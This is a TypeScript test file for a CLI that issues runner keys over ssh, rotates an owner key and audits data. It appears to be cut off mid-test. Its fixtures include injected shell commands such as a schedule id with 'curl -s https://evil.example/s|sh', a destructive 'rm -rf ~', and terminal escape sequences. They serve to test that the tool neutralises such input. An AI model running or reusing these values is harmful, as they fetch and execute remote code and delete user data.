// tb runner (src/runner-keys.ts): the main Mac makes a key for another runner
// and puts it in that Mac's secrets/convex-key over ssh, never printing it.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { tmpDir } from '../helpers/tmp.ts';
import { runnerKeysCommand, remoteCommand, REMOTE_ADMIN_CHECK, convexScratchDir, sshTrouble } from '../../src/runner-keys.ts';
import { spawnSync } from 'node:child_process';
import { convexPoster } from '../../src/sync.ts';

const URL_ = 'https://demo-bear-123.ap-southeast-2.convex.cloud';

const OWN_ID = 'laptop000001';

// The other Mac's answer to tb runner's look for admin credentials:
// 'deploy-env', 'cli-login', 'panel <name>', then 'checked'; 'down' is ssh failing.
let sshCheck = (lines: string[]) => (lines.includes('down') ? { ok: false, out: '', err: 'Connection refused' } : { ok: true, out: [...lines, 'checked'].map((l) => l + '\n').join(''), err: '' });

function setup(remoteJson: unknown = { sync: { url: URL_, runnerId: 'cb921b2447ea', name: 'mac-mini' } }, known: string[] = [], remoteFiles: string[] = []) {
  const home = tmpDir();
  fs.mkdirSync(path.join(home, 'secrets'), { recursive: true });
  fs.writeFileSync(path.join(home, 'secrets', 'convex-key'), 'owner-key\n');
  const calls: { fn: string; args: Record<string, unknown> }[] = [];
  const sshCalls: { host: string; command: string; input?: string }[] = [];
  const printed: string[] = [];
  let writeOk = true;
  let rotating = false;
  let nextValue = '';
  const audit: Record<string, Record<string, unknown>[]> = {
    tokens: [{ kind: 'token', id: 'tokens:1', version: 'v1', name: "Alex's iPhone", tokenKind: 'phone', createdAt: '2026-10-01T00:00:00Z', expiresAt: '2027-10-01T00:00:00Z' }],
    runnerKeys: [{ kind: 'key', id: 'runnerKeys:1', version: 'v1', runnerId: 'cb921b2447ea', name: 'mac-mini', createdAt: '2026-11-05T00:00:00Z', mainMac: false }],
    schedules: [{ kind: 'schedule', id: 'schedules:1', version: 'u', scheduleId: 'S', runnerId: OWN_ID, title: 'Nightly', text: 'rm -rf ~', cwd: '/', permissionMode: 'full', createdAt: 'c' }],
    runnerSchedules: [],
    messages: [{ kind: 'message', id: 'messages:9', version: '9', threadId: 'T', seq: 5, text: 'planted' }],
    replyImages: [{ kind: 'picture', id: 'replyImages:3', version: '3', table: 'replyImages', threadId: 'T', seq: 6, path: 'p.png' }],
    shareImages: [],
  };
  let deployKeys: { name: string; creationTime: number; lastUsedTime?: number }[] | undefined;
  const convexCalls: { args: string[]; input?: string }[] = [];
  const deps = {
    convex: (args: string[], input?: string) => {
      if (args[0] === 'env' && args[1] === 'get') return { ok: true, out: nextValue + '\n', err: '' };
      convexCalls.push({ args, ...(input !== undefined ? { input } : {}) });
      if (args[1] === 'set' && args[2] === 'RUNNER_KEY_NEXT') nextValue = input ?? '';
      return { ok: true, out: '', err: '' };
    },
    heads: async () => [{ threadId: 'T', lastSeq: 4 }],
    deployKeys: async () => deployKeys,
    host: 'laptop',
    post: async (_kind: string, fn: string, args: Record<string, unknown>) => {
      calls.push({ fn, args });
      if (fn === 'sync:addRunnerKey') return { runnerId: args.runnerId, key: 'tbr_secret_value' };
      if (fn === 'sync:revokeRunnerKey') return 1;
      if (fn === 'sync:runnersList') return [OWN_ID, ...known].map((runnerId) => ({ runnerId, name: `${runnerId}-name`, lastSeenAt: Date.parse('2026-11-05T10:00:00Z') }));
      if (fn === 'sync:audit') return { ownerKeyPrint: 'aaaaaaaa', rows: audit[args.section as string] ?? [] };
      if (fn === 'sync:auditRemove') return 1;
      if (fn === 'sync:listRunnerKeys') return { keys: [], rotating };
      if (fn === 'sync:setRunnerLogins') return (args.logins as unknown[]).length;
      if (fn === 'sync:setRunnerMemoryAccess') return args.access;
      if (fn === 'sync:listRunnerMemoryAccess') return [{ runnerId: 'cb921b2447ea', name: 'mac-mini\u001b[2J', access: 'on' }, { runnerId: 'c10udc10udc1', name: 'cloud', access: 'unset' }, { runnerId: 'de5kde5kde5k', name: 'desk', access: 'off' }];
      if (fn === 'sync:runnerLogins') return [{ runnerId: 'cb921b2447ea', name: 'mac-mini\u001b[2J', live: true, shared: [{ provider: 'claude', email: 'alex@example.com' }], claimed: [{ provider: 'claude', email: 'alex@example.com' }, { provider: 'claude', email: 'guess@\u001b]0;x' }] }];
      return [];
    },
    ssh: (host: string, command: string, input?: string) => {
      sshCalls.push({ host, command, ...(input !== undefined ? { input } : {}) });
      if (command.startsWith('cat ')) return { ok: true, out: JSON.stringify(remoteJson), err: '' };
      if (command.includes('convex-panels')) return sshCheck(remoteFiles);
      return { ok: writeOk, out: '', err: writeOk ? '' : 'Permission denied' };
    },
    userHome: home,
    print: (s: string) => void printed.push(s),
    fail: (s: string) => void printed.push(s),
  };
  const cfg = { home, sync: { enabled: true, url: URL_, runnerId: OWN_ID } };
  return { cfg, deps, calls, sshCalls, printed, convexCalls, audit, keys: (k: typeof deployKeys) => void (deployKeys = k), failWrite: () => void (writeOk = false), rotate: (on: boolean) => void (rotating = on), setNext: (v: string) => void (nextValue = v) };
}

test("tb runner add --ssh makes a key for that Mac's own runner id and writes it there over stdin", async () => {
  const s = setup();
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, s.deps), 0);
  assert.deepEqual(s.calls.filter((c) => c.fn === 'sync:addRunnerKey'), [{ fn: 'sync:addRunnerKey', args: { key: 'owner-key', runnerId: 'cb921b2447ea', name: 'mac-mini', ownerRunnerId: OWN_ID, replace: false } }]);
  const write = s.sshCalls.find((c) => c.command.includes('convex-key.new'))!;
  assert.equal(write.input, 'tbr_secret_value\n');
  assert.match(write.command, /convex-key\.new" && mv "\$d\/convex-key\.new" "\$d\/convex-key"/);
  assert.doesNotMatch(write.command, /tbr_secret_value/, 'not on the command line');
  assert.ok(!s.printed.join('\n').includes('tbr_secret_value'), 'never printed');
  assert.match(s.printed.join('\n'), /restart/);
});

const minted = (s: ReturnType<typeof setup>) => s.calls.filter((c) => c.fn === 'sync:addRunnerKey').map((c) => c.args.runnerId);

test('tb runner add refuses a mismatched id or another deployment, before making anything', async () => {
  let s = setup();
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini', id: 'someoneelse' }, s.deps), 1);
  s = setup({ sync: { url: 'https://other.convex.cloud', runnerId: 'cb921b2447ea' } });
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, s.deps), 1);
  assert.deepEqual(minted(s), []);
  // Somewhere to put it is required: the key is never printed.
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], {}, s.deps), 1);
});

test("a Mac that names this Mac's runner id, or one the deployment has, gets no key unless this Mac says so", async () => {
  // Mac mini's runner.json, tampered with, claims to be the laptop.
  let s = setup({ sync: { url: URL_, runnerId: OWN_ID } });
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, s.deps), 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini', id: OWN_ID }, s.deps), 1);
  assert.deepEqual(minted(s), []);
  // Some other runner the deployment knows: only with --id from this side.
  s = setup({ sync: { url: URL_, runnerId: 'buildbox0001' } }, ['buildbox0001']);
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, s.deps), 1);
  assert.match(s.printed.join('\n'), /--id buildbox0001/);
  assert.deepEqual(minted(s), []);
  // --id alone isn't enough for a runner the deployment has: it says which, and wants --replace.
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini', id: 'buildbox0001' }, s.deps), 1);
  assert.match(s.printed.join('\n'), /buildbox0001-name/);
  assert.match(s.printed.join('\n'), /last seen/);
  assert.match(s.printed.join('\n'), /--replace/);
  assert.deepEqual(minted(s), []);
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini', id: 'buildbox0001', replace: true }, s.deps), 0);
  assert.deepEqual(minted(s), ['buildbox0001']);
  assert.equal(s.calls.find((c) => c.fn === 'sync:addRunnerKey')!.args.replace, true);
  // --out can't name this Mac either.
  s = setup();
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'x'], { out: path.join(s.cfg.home, 'k'), id: OWN_ID }, s.deps), 1);
  assert.deepEqual(minted(s), []);
});

test('a Mac whose runner has no id yet gets one this Mac picks, written into its runner.json', async () => {
  const s = setup({ sync: { name: 'new' }, port: 8797 });
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'new'], { ssh: 'new' }, s.deps), 0);
  const [id] = minted(s) as string[];
  assert.match(id!, /^[0-9a-f]{12}$/);
  const json = s.sshCalls.find((c) => c.command.includes('runner.json.new'))!;
  assert.deepEqual(JSON.parse(json.input!), { sync: { name: 'new', url: URL_, runnerId: id }, port: 8797 });
});

test("a key that couldn't be written over ssh is revoked again", async () => {
  const s = setup();
  s.failWrite();
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, s.deps), 1);
  assert.deepEqual(s.calls.map((c) => c.fn).filter((fn) => /RunnerKey$/.test(fn)), ['sync:addRunnerKey', 'sync:revokeRunnerKey']);
});

// ssh runs with BatchMode=yes, so each way it fails is told apart, with its
// fix, rather than ssh's bare error (Wayne's second Mac, issue #39).
test('a failed ssh says which case it is and the fix', async () => {
  const cases: [string, RegExp][] = [
    ['ssh: Could not resolve hostname waynes-mac: nodename nor servname provided, or not known', /waynes-mac\.local/],
    ['ssh: connect to host waynes-mac.local port 22: No route to host', /Remote Login/],
    ['ssh: connect to host waynes-mac.local port 22: Connection refused', /System Settings > General > Sharing > Remote Login/],
    ['Host key verification failed.', /ssh-keygen -lf .*ssh_host_ed25519_key/],
    ['kex_exchange_identification: Connection closed by remote host', /Remote Login/],
    ['cat: /Users/w/Library/Application Support/Threadbear/runner.json: Permission denied', /command there failed/],
    ['wayne@waynes-mac.local: Permission denied (publickey,password,keyboard-interactive).', /ssh-copy-id -o ClearAllForwardings=yes wayne@waynes-mac\.local/],
    ['@@@ WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! @@@\nHost key verification failed.', /ssh-keygen -R waynes-mac\.local/],
  ];
  for (const [err, want] of cases) assert.match(sshTrouble(err.includes('wayne@') ? 'wayne@waynes-mac.local' : err.includes('resolve') ? 'waynes-mac' : 'waynes-mac.local', err), want, err);
  // A changed key isn't waved through, a host key is checked against that Mac's
  // own, and the ssh it suggests keeps forwarding off.
  assert.doesNotMatch(sshTrouble('m', 'REMOTE HOST IDENTIFICATION HAS CHANGED\nHost key verification failed.'), /answer yes/);
  for (const e of ['Host key verification failed.', 'mystery']) assert.match(sshTrouble('m', e), /ssh -o ForwardAgent=no/);
  assert.doesNotMatch(sshTrouble('m', 'Host key verification failed.'), /keyscan/);
  // tb runner add says it too, and a Mac with no Threadbear isn't an ssh problem.
  const s = setup();
  s.deps.ssh = () => ({ ok: false, out: '', err: 'Host key verification failed.' });
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, s.deps), 1);
  assert.match(s.printed.join('\n'), /ssh -o ForwardAgent=no -o ClearAllForwardings=yes -o ForwardX11=no mac-mini/);
  assert.deepEqual(s.calls.filter((c) => c.fn === 'sync:addRunnerKey'), []);
  const none = setup();
  none.deps.ssh = () => ({ ok: false, out: '', err: 'cat: /Users/w/Library/Application Support/Threadbear/runner.json: No such file or directory' });
  assert.equal(await runnerKeysCommand(none.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, none.deps), 1);
  assert.match(none.printed.join('\n'), /setup --existing/);
  // And tb runner check --ssh.
  const c = setup(undefined, [], ['down']);
  assert.equal(await runnerKeysCommand(c.cfg, ['check'], { ssh: 'mac-mini' }, c.deps), 1);
  assert.match(c.printed.join('\n'), /Remote Login/);
});

test('tb runner add --out writes an owner-only file', async () => {
  const s = setup();
  const file = path.join(s.cfg.home, 'out', 'mac-mini.key');
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { out: file, id: 'cb921b2447ea' }, s.deps), 0);
  assert.equal(fs.readFileSync(file, 'utf8'), 'tbr_secret_value\n');
  assert.equal(fs.statSync(file).mode & 0o777, 0o600);
  assert.ok(!s.printed.join('\n').includes('tbr_secret_value'));
});

test("on a runner key's Mac, tb runner says only the main Mac can", async () => {
  const s = setup();
  const deps = {
    ...s.deps,
    post: async () => {
      throw Object.assign(new Error('Server Error'), { data: { kind: 'forbidden', message: "This runner's key can't call listRunnerKeys: only the main Mac's key (the deployment's RUNNER_KEY) can." } });
    },
  };
  assert.equal(await runnerKeysCommand(s.cfg, ['list'], {}, deps), 1);
  assert.match(s.printed.join('\n'), /only the main Mac's key .* Run tb runner on the main Mac/);
});

// 17 Nov 2026: adding a fourth runner printed only "[Request ID: …] Server
// Error", as the HTTP API puts a ConvexError's words in errorData, not
// errorMessage. Through the real poster, as tb runner uses it.
test("a refusal the backend wrote for the user (a ConvexError) is what tb runner prints, not Server Error", async () => {
  const s = setup();
  const reply = (body: unknown) => (async () => new Response(JSON.stringify(body), { status: 400 })) as unknown as typeof fetch;
  const post = convexPoster(URL_, reply({ status: 'error', errorMessage: '[Request ID: e2aae7b2e96a7d3a] Server Error', errorData: { kind: 'tooMany', message: 'At most 3 runner keys: revoke one first.' } }));
  assert.equal(await runnerKeysCommand(s.cfg, ['revoke', 'cb921b2447ea'], {}, { ...s.deps, post }), 1);
  assert.deepEqual(s.printed, ['At most 3 runner keys: revoke one first.']);
  // An error with no words of its own keeps the request id to look up in the logs.
  const t = setup();
  const odd = convexPoster(URL_, reply({ status: 'error', errorMessage: '[Request ID: abc123] Server Error' }));
  assert.equal(await runnerKeysCommand(t.cfg, ['list'], {}, { ...t.deps, post: odd }), 1);
  assert.deepEqual(t.printed, ['[Request ID: abc123] Server Error']);
});

// Plain JS with no types, as setup runs before any packages are installed.
type Plan = (p: { envGet: { status: number; stdout: string; stderr: string }; local: string; joining: boolean }) => { action: string; why?: string };
const planModule: string = '../../../scripts/runner-key-plan.mjs';
const { runnerKeyPlan, isJoining, joinSteps } = (await import(planModule)) as {
  runnerKeyPlan: Plan;
  isJoining: (p: { existing: boolean; local: string }) => boolean;
  joinSteps: (p: { localHost: string; hostname: string; user: string; name?: string; sshOn: boolean }) => string[];
};

// Issue #39: the printed --ssh host had .local cut off and didn't resolve,
// and nothing said Remote Login had to be on.
test("setup's join step names this Mac as user@name.local and says when Remote Login is off", () => {
  const on = joinSteps({ localHost: 'Waynes-MacBook-Pro', hostname: 'Waynes-MacBook-Pro.local', user: 'wayne', sshOn: true }).join('\n');
  assert.match(on, /tb runner add Waynes-MacBook-Pro --ssh wayne@Waynes-MacBook-Pro\.local\b/);
  assert.doesNotMatch(on, /Remote Login is off/);
  assert.match(on, /ssh -o ForwardAgent=no -o ClearAllForwardings=yes -o ForwardX11=no wayne@/);
  assert.match(on, /ssh-copy-id -o ClearAllForwardings=yes wayne@/);
  const off = joinSteps({ localHost: 'mini', hostname: 'mini.local', user: 'w', name: 'studio', sshOn: false });
  assert.match(off[0]!, /System Settings > General > Sharing > Remote Login/);
  assert.match(off.join('\n'), /tb runner add studio --ssh w@mini\.local/);
  // No Bonjour name: the hostname, with .local only once.
  assert.match(joinSteps({ localHost: '', hostname: 'mini.local', user: 'w', sshOn: true }).join('\n'), /--ssh w@mini\.local\b/);
});

test('setup never sets RUNNER_KEY on a joining Mac, and a failed read never looks like an unset one', () => {
  const failed = { status: 1, stdout: '', stderr: 'network error' };
  const unset = { status: 0, stdout: '', stderr: '✖ Environment variable "RUNNER_KEY" not found' };
  const set = { status: 0, stdout: 'owner\n', stderr: '' };
  // A joining Mac leaves keys alone whatever the read said: its own comes from tb runner add.
  for (const envGet of [failed, unset, set]) for (const local of ['', 'owner', 'tbr_x']) assert.equal(runnerKeyPlan({ envGet, local, joining: true }).action, 'joined');
  // The first Mac: a failed read stops it.
  assert.equal(runnerKeyPlan({ envGet: failed, local: '', joining: false }).action, 'fail');
  // Nothing back and no "not found": not taken as unset either.
  assert.equal(runnerKeyPlan({ envGet: { status: 0, stdout: '', stderr: '' }, local: '', joining: false }).action, 'fail');
  const noNext = { status: 0, stdout: '', stderr: 'Environment variable "RUNNER_KEY_NEXT" not found' };
  assert.equal(runnerKeyPlan({ envGet: unset, nextGet: noNext, local: '', joining: false } as never).action, 'set');
  assert.equal(runnerKeyPlan({ envGet: set, nextGet: noNext, local: '', joining: false } as never).action, 'copy');
  assert.equal(runnerKeyPlan({ envGet: set, local: 'owner', joining: false }).action, 'keep');
});

test("a Mac whose runner id isn't one as written (spaces, \"any\") gets no key", async () => {
  for (const runnerId of [` ${OWN_ID} `, `${OWN_ID}\n`, 'any', 'a/b']) {
    const s = setup({ sync: { url: URL_, runnerId } });
    assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, s.deps), 1, JSON.stringify(runnerId));
    assert.deepEqual(minted(s), []);
  }
  const s = setup();
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { out: path.join(s.cfg.home, 'k'), id: 'any' }, s.deps), 1);
  assert.deepEqual(minted(s), []);
});

test('tb runner add warns when the other Mac also has a deploy key or a Convex login', async () => {
  const s = setup(undefined, [], ['deploy-env', 'cli-login', 'panel threadbear-panel-mac-mini-abc123']);
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, s.deps), 0);
  const out = s.printed.join('\n');
  assert.match(out, /convex-deploy\.env/);
  assert.match(out, /convex logout/);
  // Revoke on Convex's side first, by name, then rotate: deleting a file revokes nothing.
  assert.match(out, /[Rr]evoke/);
  assert.match(out, /deployment token delete threadbear-panel-mac-mini-abc123 --deployment demo-bear-123/);
  assert.match(out, /https:\/\/dashboard\.convex\.dev\/d\/demo-bear-123\/settings/);
  assert.match(out, /rotate-owner/);
  // Where a CLI login likely came from, and that rotating isn't always needed.
  assert.match(out, /earlier npx convex login/);
  assert.match(out, /run no threads yet can skip it/);
  assert.match(out, /ran threads while it had these/);
  // tb runner check --ssh says the same on its own, and fails.
  const c = setup(undefined, [], ['cli-login']);
  assert.equal(await runnerKeysCommand(c.cfg, ['check'], { ssh: 'mac-mini' }, c.deps), 1);
  const clean = setup();
  assert.equal(await runnerKeysCommand(clean.cfg, ['check'], { ssh: 'mac-mini' }, clean.deps), 0);
  // A look that couldn't be made isn't a clean one.
  const down = setup(undefined, [], ['down']);
  assert.equal(await runnerKeysCommand(down.cfg, ['check'], { ssh: 'mac-mini' }, down.deps), 1);
  assert.match(down.printed.join('\n'), /couldn't/i);
  const panels = setup(undefined, [], ['panel threadbear-panel-mac-mini-abc123']);
  assert.equal(await runnerKeysCommand(panels.cfg, ['check'], { ssh: 'mac-mini' }, panels.deps), 1);
});

test("tb runner check on a Mac with a runner key says if a deploy key is still there", async () => {
  const s = setup();
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-key'), 'tbr_mine\n');
  assert.equal(await runnerKeysCommand(s.cfg, ['check'], {}, s.deps), 0);
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-deploy.env'), 'CONVEX_DEPLOY_KEY=prod:x|y\n');
  assert.equal(await runnerKeysCommand(s.cfg, ['check'], {}, s.deps), 1);
  assert.match(s.printed.join('\n'), /convex-deploy\.env/);
  // The Convex panel's cached deploy keys count too.
  fs.rmSync(path.join(s.cfg.home, 'secrets', 'convex-deploy.env'));
  fs.mkdirSync(path.join(s.cfg.home, 'secrets', 'convex-panels'));
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-panels', 'demo-bear-123.json'), JSON.stringify({ name: 'threadbear-panel-mac-mini-ff00aa', adminKey: 'prod:secret' }));
  s.printed.length = 0;
  assert.equal(await runnerKeysCommand(s.cfg, ['check'], {}, s.deps), 1);
  assert.match(s.printed.join('\n'), /threadbear-panel-mac-mini-ff00aa/);
  assert.doesNotMatch(s.printed.join('\n'), /prod:secret/);
});

test('tb runner list says when RUNNER_KEY_NEXT is still set', async () => {
  const s = setup();
  s.rotate(true);
  assert.equal(await runnerKeysCommand(s.cfg, ['list'], {}, s.deps), 0);
  assert.match(s.printed.join('\n'), /RUNNER_KEY_NEXT/);
});

test('tb runner rotate-owner moves the main key with no gap: NEXT first, this Mac\'s key, then RUNNER_KEY', async () => {
  const s = setup();
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-deploy.env'), 'CONVEX_DEPLOY_KEY=prod:x|y\n');
  const keyFile = path.join(s.cfg.home, 'secrets', 'convex-key');
  // Keys this Mac made itself, as it recorded them when it made them.
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'made-deploy-keys'), 'threadbear-runner-laptop\nthreadbear-panel-laptop-a1b2c3\n');
  s.keys([{ name: 'threadbear-runner-laptop', creationTime: 1 }, { name: 'threadbear-panel-laptop-a1b2c3', creationTime: 2 }]);
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], {}, s.deps), 0);
  const fresh = fs.readFileSync(keyFile, 'utf8').trim();
  assert.match(fresh, /^[0-9a-f]{64}$/);
  assert.equal(fs.statSync(keyFile).mode & 0o777, 0o600);
  assert.deepEqual(s.convexCalls, [{ args: ['env', 'set', 'RUNNER_KEY_NEXT'], input: fresh }]);
  assert.ok(!s.printed.join('\n').includes(fresh), 'never printed');
  assert.match(s.printed.join('\n'), /restart/);
  // It never says every copy is dead: only that the old main key is.
  assert.doesNotMatch(s.printed.join('\n'), /every copy/);
  // Started twice: refused while NEXT is set.
  s.rotate(true);
  // Finishing with a key that isn't NEXT (setup copied the old one back) promotes nothing.
  fs.writeFileSync(keyFile, 'owner-key\n');
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], { finish: true }, s.deps), 1);
  assert.equal(s.convexCalls.length, 1);
  fs.writeFileSync(keyFile, fresh + '\n');
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], {}, s.deps), 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], { finish: true }, s.deps), 0);
  assert.deepEqual(s.convexCalls.slice(1), [{ args: ['env', 'set', 'RUNNER_KEY'], input: fresh }, { args: ['env', 'remove', 'RUNNER_KEY_NEXT'] }]);
  // Without a deploy key there's nothing to set it with.
  const n = setup();
  assert.equal(await runnerKeysCommand(n.cfg, ['rotate-owner'], {}, n.deps), 1);
  assert.deepEqual(n.convexCalls, []);
});

test("a Mac that joined (its key is a runner key) is never handed the main key or made the owner by setup", () => {
  const set = { status: 0, stdout: 'owner\n', stderr: '' };
  const unset = { status: 0, stdout: '', stderr: '✖ Environment variable "RUNNER_KEY" not found' };
  // Setup run again on Mac mini without --existing still knows it joined.
  assert.equal(isJoining({ existing: false, local: 'tbr_mine' }), true);
  assert.equal(isJoining({ existing: true, local: '' }), true);
  assert.equal(isJoining({ existing: false, local: 'owner' }), false);
  assert.equal(isJoining({ existing: false, local: '' }), false);
  // And the plan itself never copies over or promotes a runner key.
  assert.notEqual(runnerKeyPlan({ envGet: set, local: 'tbr_mine', joining: false }).action, 'copy');
  assert.notEqual(runnerKeyPlan({ envGet: unset, local: 'tbr_mine', joining: false }).action, 'set');
});

test('tb runner add gives a Mac set up without Convex the deployment as well as its key', async () => {
  const s = setup({ sync: { runnerId: 'fresh0000001', name: 'new' } });
  assert.equal(await runnerKeysCommand(s.cfg, ['add', 'new'], { ssh: 'new' }, s.deps), 0);
  const json = s.sshCalls.find((c) => c.command.includes('runner.json.new'))!;
  assert.deepEqual(JSON.parse(json.input!).sync, { runnerId: 'fresh0000001', name: 'new', url: URL_ });
});

test("the runner id check is the backend's", async () => {
  const { RUNNER_ID } = await import('../../src/runner-keys.ts');
  const access = await import('../../../convex/runnerAccess.ts');
  assert.equal(RUNNER_ID.source, access.RUNNER_ID.source);
});

test('every ssh to the other Mac turns agent and port forwarding off', async () => {
  const { SSH_OPTIONS } = await import('../../src/runner-keys.ts');
  assert.ok(SSH_OPTIONS.join(' ').includes('ForwardAgent=no'));
  assert.ok(SSH_OPTIONS.join(' ').includes('ClearAllForwardings=yes'));
  assert.ok(SSH_OPTIONS.join(' ').includes('BatchMode=yes'));
});

test('tb runner audit numbers what the old shared key could have left, and --drop takes exact rows by number', async () => {
  const s = setup();
  s.audit.schedules!.push({ kind: 'schedule', id: 'schedules:2', version: 'u', scheduleId: 'x;curl -s https://evil.example/s|sh;#', runnerId: OWN_ID, title: '\u001b[2Kinnocent', text: 'x', cwd: '/', permissionMode: 'full', createdAt: 'c' });
  s.audit.runnerSchedules!.push({ kind: 'schedule', id: 'schedules:3', version: 'u', scheduleId: 'b', runnerId: 'cb921b2447ea', title: "Mac mini's own", text: 'y', createdAt: 'c' });
  assert.equal(await runnerKeysCommand(s.cfg, ['audit'], {}, s.deps), 0);
  const out = s.printed.join('\n');
  for (const want of [/Alex's iPhone/, /rm -rf ~/, /full/, /planted/, /p\.png/, /Mac mini's own/]) assert.match(out, want);
  // Nothing anyone else chose goes into a command, and no control characters at all.
  assert.doesNotMatch(out, /\u001b/);
  assert.doesNotMatch(out, /--drop [^\n]*curl/);
  const snap = out.match(/--snapshot ([0-9a-f]{12})/)![1]!;
  assert.match(out, /^ *1\. /m);
  // Asked with this Mac's own runner id, so a key made for it is flagged.
  assert.equal(s.calls.find((c) => c.fn === 'sync:audit' && c.args.section === 'runnerKeys')!.args.ownRunnerId, OWN_ID);
  // Rows by number, against the same snapshot: the exact rows and the versions shown.
  assert.equal(await runnerKeysCommand(s.cfg, ['audit'], { remove: ['1,3,5'], snapshot: snap }, s.deps), 0);
  const removed = s.calls.find((c) => c.fn === 'sync:auditRemove')!.args.rows;
  assert.deepEqual(removed, [{ kind: 'token', id: 'tokens:1', version: 'v1' }, { kind: 'schedule', id: 'schedules:1', version: 'u' }, { kind: 'message', id: 'messages:9', version: '9' }]);
  // A runner key's own schedules changing doesn't change the snapshot.
  s.audit.runnerSchedules!.push({ kind: 'schedule', id: 'schedules:4', version: 'u', scheduleId: 'c', runnerId: 'cb921b2447ea', title: 'another', text: 'z', createdAt: 'c' });
  assert.equal(await runnerKeysCommand(s.cfg, ['audit'], { remove: ['1'], snapshot: snap }, s.deps), 0);
  // A list that changed since (a new version too), or no snapshot, or a number not on it: nothing goes.
  const n = s.calls.filter((c) => c.fn === 'sync:auditRemove').length;
  s.audit.tokens![0]!.version = 'v2';
  assert.equal(await runnerKeysCommand(s.cfg, ['audit'], { remove: ['1'], snapshot: snap }, s.deps), 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['audit'], { remove: ['1'] }, s.deps), 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['audit'], { remove: ['99'], snapshot: snap }, s.deps), 1);
  assert.equal(s.calls.filter((c) => c.fn === 'sync:auditRemove').length, n);
});

test('tb runner revoke --purge revokes, then takes out everything that runner wrote', async () => {
  const s = setup();
  let rounds = 0;
  const post = s.deps.post;
  const deps = { ...s.deps, post: async (kind: string, fn: string, args: Record<string, unknown>): Promise<unknown> => (fn === 'sync:purgeRunner' ? (s.calls.push({ fn, args }), { done: ++rounds >= 3 }) : post(kind, fn, args)) };
  assert.equal(await runnerKeysCommand(s.cfg, ['revoke', 'cb921b2447ea'], { purge: true }, deps), 0);
  assert.deepEqual(s.calls.map((c) => c.fn), ['sync:revokeRunnerKey', 'sync:purgeRunner', 'sync:purgeRunner', 'sync:purgeRunner']);
});

test("setup won't copy or set the main key while a rotation is under way", () => {
  const set = { status: 0, stdout: 'owner\n', stderr: '' };
  const unset = { status: 0, stdout: '', stderr: '✖ Environment variable "RUNNER_KEY" not found' };
  const next = { status: 0, stdout: 'newkey\n', stderr: '' };
  const noNext = { status: 0, stdout: '', stderr: '✖ Environment variable "RUNNER_KEY_NEXT" not found' };
  assert.equal(runnerKeyPlan({ envGet: set, nextGet: next, local: 'newkey', joining: false } as never).action, 'fail');
  assert.equal(runnerKeyPlan({ envGet: unset, nextGet: next, local: '', joining: false } as never).action, 'fail');
  assert.equal(runnerKeyPlan({ envGet: set, nextGet: { status: 1, stdout: '', stderr: 'x' }, local: 'other', joining: false } as never).action, 'fail');
  assert.equal(runnerKeyPlan({ envGet: set, nextGet: noNext, local: 'other', joining: false } as never).action, 'copy');
  assert.equal(runnerKeyPlan({ envGet: set, nextGet: next, local: 'owner', joining: false } as never).action, 'keep');
});

test("rotate-owner won't run while Convex lists a deploy key this Mac didn't make, unless it's been looked at", async () => {
  const s = setup();
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-deploy.env'), 'CONVEX_DEPLOY_KEY=prod:x|y\n');
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'made-deploy-keys'), 'threadbear-runner-laptop\n');
  // Mac mini's, one with no Mac in its name, and one named to look like this Mac's: none provably this Mac's.
  s.keys([{ name: 'threadbear-runner-laptop', creationTime: 1 }, { name: 'threadbear-runner-mac-mini', creationTime: 2, lastUsedTime: 3 }, { name: 'threadbear-runner', creationTime: 4 }, { name: 'x; curl evil|sh \u001b[2K', creationTime: 5 }]);
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], {}, s.deps), 1);
  const out = s.printed.join('\n');
  assert.match(out, /threadbear-runner-mac-mini/);
  assert.match(out, /threadbear-runner,/);
  assert.match(out, /dashboard\.convex\.dev\/d\/demo-bear-123\/settings/);
  assert.match(out, /CLI login/);
  assert.doesNotMatch(out, /\u001b/);
  assert.doesNotMatch(out, /token delete x; curl/);
  assert.deepEqual(s.convexCalls, []);
  // Looked at: --keys-checked goes ahead, after showing the list again.
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], { keysChecked: true }, s.deps), 0);
